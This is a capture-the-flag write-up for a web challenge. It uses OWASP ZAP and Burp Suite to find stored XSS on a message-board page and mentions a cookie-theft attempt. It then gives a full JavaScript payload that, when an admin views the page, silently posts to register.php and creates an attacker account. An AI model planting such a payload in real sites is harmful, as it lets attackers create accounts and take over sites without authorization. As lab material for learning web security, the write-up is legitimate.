**Lessons Learned** - Using a variety of vulnerability scanning tools and techniques was a key lesson learned in this challenge. A detailed understanding of the site map and page interaction through proxy HTTP analysis is essential for properly evaluating potential attack vectors.  

**Mission**- Break into the server through the IP address and find the flag


**Solution**
1) With OWASP Zap we can run a automated vulnerability scan on the IP address and determine that there is potential for both persistent and reflected XSS on the "messageboard.php" page.  

2) We can first attempt to send users' cookies to our own server by injecting script tags, but we will find that these cookies do not validate authentication.  Instead, it says on the front page that administrators can create new users on the "register.php" page, so we will have to write a script that redirects to this page and creates a user with our credentials.  Use Burpsuite to capture headers and determine proper content and formatting.

Note: Based on commix and manual attempts, PHP and SQL are not injectable in any forms on the website, and PHP tags are formatted out of the messageboard page. 

3) Write a script in javascript which attempts to make a user on the register page:
```javascript
<script>
var url = "http://{WEBSITE IP}/register.php";

var xhr = new XMLHttpRequest();
xhr.open("POST", url);

xhr.setRequestHeader("Accept", "application/json");
xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
xhr.setRequestHeader("Content-Disposition", "form-data");

xhr.onreadystatechange = function(){
        
        if(xhr.readyState == 4){       
                console.log(xhr.responseText);       
}};

var data = "username=user&password=user&action=Register"

xhr.send(data);
</script>

```

**Explanation** - The script is run when a user accesses the messageboard page because the script html tags force it to be automatically run.  It creates a POST HTTP request with the necessary headers pointed at the "register.php" page, and then inserts the "data" variable into the body of the request.  Now, when an admin accesses the page, the username and password are both set to "user".